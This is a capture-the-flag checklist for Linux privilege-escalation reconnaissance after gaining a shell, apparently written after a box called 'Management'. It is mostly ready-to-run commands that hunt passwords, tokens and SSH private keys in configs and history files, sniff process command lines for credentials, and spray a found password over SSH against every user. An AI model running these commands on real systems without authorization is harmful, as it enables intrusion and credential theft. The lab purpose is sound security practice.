# CTF Linux post-foothold recon — run this FIRST, every time

The moment you land a shell (even an unprivileged service account), do this ordered sweep **before** any deep/exotic analysis. Most user→user and user→root steps fall out of these basics. Password reuse is king.

## 1. Who/where am I
```bash
id; whoami; hostname; uname -a; cat /etc/os-release
```

## 2. Users & who you could become  ← the one we skipped on Management
```bash
# real login users: shells + UID>=1000 + home dirs
grep -vE '/(nologin|false|sync)$' /etc/passwd
awk -F: '$3>=1000{print $1" uid="$3" home="$6" shell="$7}' /etc/passwd
# interesting group memberships (sudo/adm/docker/lxd/disk/_laurel/shadow)
cat /etc/group | grep -iE 'sudo|adm|docker|lxd|disk|shadow|wheel|backup'
ls -la /home                 # whose homes exist, perms (700 = can't read)
```
Takeaways: the target user is usually the only non-service UID≥1000 with a bash shell. If they're NOT in any app DB/LDAP, their cred is a **local file / reuse**, not a directory lookup.

## 3. Privilege levers
```bash
sudo -n -l 2>/dev/null; sudo -l 2>/dev/null          # NOPASSWD rules → often instant root (GTFOBins)
find / -perm -4000 -type f 2>/dev/null               # SUID
find / -perm -2000 -type f 2>/dev/null               # SGID
/usr/sbin/getcap -r / 2>/dev/null; getcap -r / 2>/dev/null   # caps (cap_setuid/dac_read_search)
```

## 4. Internal services (pivot surface)
```bash
ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null    # localhost-only services run by other users?
ps -eo pid,user,cmd | grep -vE '\[' | sort -u        # who runs what
```

## 5. Scheduled jobs (user/root code exec)
```bash
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.*; crontab -l 2>/dev/null
systemctl list-timers --all --no-pager
# live watch (~4 min) — catch creds passed on a cmdline by cron/sim-admin:
timeout 240 sh -c 'p=" ";while :;do for c in /proc/[0-9]*/cmdline;do d=$(tr "\0" " " <"$c" 2>/dev/null);pid=${c#/proc/};pid=${pid%/cmdline};case $p in *"<$pid:$d>"*);;*)p="$p<$pid:$d>";echo "$(date +%T) $pid $d";;esac;done;sleep 0.3;done' 2>/dev/null
```

## 6. Credential hunting (where passwords actually hide)
```bash
# app configs (DB creds, API keys, LDAP binds)
grep -rliE 'password|passwd|secret|api[_-]?key|token' /var/www /opt /etc 2>/dev/null | head
cat /var/www/*/config* /opt/*/config* 2>/dev/null
# the current user's / readable homes
cat ~/.bash_history ~/.ssh/id_* ~/.*_history 2>/dev/null
find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null | grep -v /proc
# backups & dumps
ls -la /var/backups /opt/backup* /srv 2>/dev/null; find / -name '*.bak' -o -name '*.old' 2>/dev/null | head
```
Encrypted app secret (DB/LDAP/mail password)? **Decrypt it on the box with the app's own key file + live value** — never retype base64 into a terminal (see lesson 1).

## 7. Writable things root/other-users execute
```bash
find / -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|run|tmp|dev|var/tmp)' | head -40
# NB: find -writable FOLLOWS SYMLINKS. Verify hits with: ls -la / readlink -f  (a -> /dev/null is a false positive)
```

## 8. Reuse everything (do this as soon as you have ANY password)
```bash
for u in $(awk -F: '$7~/sh$/{print $1}' /etc/passwd); do
  echo "== $u =="; sshpass -p "$PW" ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no -o StrictHostKeyChecking=no $u@$IP id 2>/dev/null
done
# also: su - <user>  with every password you hold
```

## 9. Flags
```bash
cat /home/*/user.txt 2>/dev/null; cat /root/root.txt 2>/dev/null
```

---
## Meta-lessons (hard-won on Management)
1. **Decrypt-on-box with native key material.** `InvalidTag`/decrypt-fail = wrong key **OR corrupted input**. Check input corruption (retyped base64, key file newline) *before* concluding "key rotated." Reproduce with the app's own crypto.
2. **`find -writable` follows symlinks** → `-> /dev/null` masked units look writable but aren't a vector. Confirm with `ls -la`.
3. **Don't rabbit-hole.** Obfuscated blobs, unreadable audit logs, empty apps = likely decoys. Exhaust the cheap basics (passwd, sudo -l, configs, reuse) first.
4. **The target user's cred lives where they're provisioned.** Not in LDAP/GLPI? → local file or password reuse from a service/app config.
